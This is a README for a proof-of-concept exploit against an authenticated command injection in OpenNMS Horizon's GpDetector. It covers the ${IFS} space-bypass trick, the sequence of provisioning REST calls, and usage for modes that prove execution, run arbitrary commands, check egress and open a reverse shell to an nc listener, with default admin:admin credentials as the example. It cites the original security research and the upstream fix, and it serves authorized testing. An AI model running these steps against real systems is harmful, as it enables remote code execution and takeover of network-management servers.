# OpenNMS Horizon — GpDetector authenticated command injection PoC

A proof-of-concept for the **authenticated command injection** in OpenNMS Horizon's
provisioning `GpDetector` (`org.opennms.netmgt.provision.detector.generic.GpDetector`),
the second half of the vulnerability chain published by SonarSource in
*[OpenNMS Vulnerabilities: Securing Code against Attackers' Unexpected Ways](https://www.sonarsource.com/blog/opennms-vulnerabilities-securing-code-against-attackers-unexpected-ways/)*.

> **Authorized testing only.** This tool is for systems you own or have explicit
> written permission to test. Running it against systems you do not control is illegal.

## Affected / fixed

| | |
|---|---|
| Vulnerable | OpenNMS Horizon **< 31.0.4** (tested against `30.0.5-SNAPSHOT`) |
| Fixed | Horizon **31.0.4** / Meridian **2023.1.0** |
| Fix | [`OpenNMS/opennms#5676`](https://github.com/OpenNMS/opennms/pull/5676) — rejects any `script` outside `$OPENNMS_HOME` |
| CVE | The command injection itself has **no standalone CVE in NVD**; it was chained with the unauthenticated stored XSS tracked as **[CVE-2023-0846](https://nvd.nist.gov/vuln/detail/CVE-2023-0846)** |

## How it works

`GpDetector.connect()` builds a command string from its `script` parameter and passes it
to `execRunner.exec`, which splits on spaces and calls `Runtime.exec`. There is no
allow-list on `argv[0]`, so a `script` value of `/bin/bash -c <command>` runs an
arbitrary shell command under the OpenNMS service account (usually `opennms`).

Because `Runtime.exec` does not invoke a shell, literal spaces are eaten by the Java-side
space split. The PoC replaces spaces with `${IFS}`, which bash expands back to whitespace
inside `bash -c`:

```
/bin/bash -c id${IFS}-un   ->   bash -c "id -un"
```

The PoC drives the **authenticated** path over the provisioning REST API:

1. `POST /rest/foreignSources` — create a foreign source with a malicious `GpDetector`.
2. `POST /rest/requisitions` — create a requisition/node/interface to scan.
3. `PUT  /rest/requisitions/<fs>/import?rescanExisting=true` — trigger Provisiond.
4. `GET  /rest/nodes/.../ipinterfaces/.../services` — read the detected service
   (the in-band oracle) or fetch command output from the web root.

This skips the SNMP-trap-spoofing + XSS staging used in the original research, which is
only needed when you do **not** already hold admin credentials.

## Install

```bash
pip install -r requirements.txt
```

## Usage

```bash
python3 opennms_gpdetector_rce.py --help
```

### 1. Prove code execution (no listener required)

Runs `echo <token>` and matches the token against the service banner. If the service
appears, the detector executed the script and its stdout matched.

```bash
python3 opennms_gpdetector_rce.py \
  --base http://nms.example.com/opennms \
  --user admin --password admin \
  prove
```

### 2. Run a command and read the output

Writes stdout into the Jetty web root, then fetches it over HTTP:

```bash
python3 opennms_gpdetector_rce.py \
  --base http://nms.example.com/opennms \
  exec 'id'
```

The file is written to `--webroot` and fetched from `--fetch-base` (default `--base`).
If your build serves the webapp under a different context, adjust `--webroot` and/or
`--fetch-base` (e.g. `--fetch-base http://host/opennms`).

### 3. Out-of-band egress check

```bash
# terminal 1
python3 -m http.server 8001

# terminal 2
python3 opennms_gpdetector_rce.py ... \
  --lhost 192.0.2.10 --lport 8001 egress
```

### 4. Reverse shell (`base64` + `setsid`)

`setsid` detaches the shell so the short-lived detector process does not reap it when
`destroy()` runs.

```bash
# terminal 1
nc -lvnp 4444

# terminal 2
python3 opennms_gpdetector_rce.py ... \
  --lhost 192.0.2.10 --lport 4444 shell
```

### Cleanup

The PoC deletes its foreign source and requisition afterwards unless `--keep` is set.
To clean up a named source manually:

```bash
python3 opennms_gpdetector_rce.py --base ... cleanup <foreign-source-name>
```

## Options

| Flag | Default | Meaning |
|---|---|---|
| `--base` | *(required)* | OpenNMS base URL, e.g. `http://host/opennms` |
| `--user` / `--password` | `admin` / `admin` | OpenNMS credentials |
| `--host` | – | Optional `Host:` header (vhost) |
| `--interface` | `127.0.0.2` | IP assigned to the requisition node |
| `--wait` | `35` | Seconds to wait for Provisiond |
| `--timeout-ms` | `30000` | GpDetector `timeout` parameter |
| `--webroot` | `/opt/opennms/jetty-webapps/opennms` | Filesystem dir for `exec` output |
| `--fetch-base` | `--base` | HTTP base used to fetch `exec` output |
| `--lhost` / `--lport` | `127.0.0.1` / `4444` | Listener for `egress`/`shell` |
| `--keep` | off | Keep the foreign source/requisition |
| `--no-pause` | off | Skip the "listener up?" prompt |

## What you should see (proof mode)

```
[*] proving execution with token 7KQ2ZP9A (script: /bin/bash -c echo${IFS}7KQ2ZP9A)
[*] POST foreignSources/poc7kq2zp9a -> 200
[*] POST requisitions -> 200
[*] PUT import (poc7kq2zp9a) -> 202
[*] node 3 services: ['DIAG-ICMP', 'poc7kq2zp9a-gp']
[+] RCE confirmed: GpDetector executed the script and the banner matched its stdout
```

`DIAG-ICMP` is a control detector that ships with OpenNMS; its presence proves detection
actually ran. The `*-gp` entry is the payload detector, and its presence means the
banner regex matched the script's stdout.

## Limitations / notes

- Authenticated only — you need valid credentials (default `admin:admin` is common in labs).
- `exec` output depends on the Jetty web root path and file-writing permissions of the
  service account; `prove` is the most reliable confirmation.
- The reverse shell may be reaped without `setsid`; the harness already uses it.
- OpenNMS is intended for private networks, not direct internet exposure.

## References

- SonarSource research: <https://www.sonarsource.com/blog/opennms-vulnerabilities-securing-code-against-attackers-unexpected-ways/>
- CVE-2023-0846 (chained XSS): <https://nvd.nist.gov/vuln/detail/CVE-2023-0846>
- XSS patch (PR #5506): <https://github.com/OpenNMS/opennms/pull/5506/files>
- Command-injection fix (PR #5676 / commit `b4698fd`): <https://github.com/OpenNMS/opennms/pull/5676/commits/b4698fd84910e0b778495b4e53733f18506ea1fb>
- Related Horizon 30.x post-auth issues: [CVE-2023-40315](https://nvd.nist.gov/vuln/detail/CVE-2023-40315), [CVE-2023-40612](https://nvd.nist.gov/vuln/detail/CVE-2023-40612), [CVE-2023-0872](https://nvd.nist.gov/vuln/detail/CVE-2023-0872)

## License

MIT — see [LICENSE](LICENSE). Provided as-is, for authorized security testing and
education only.
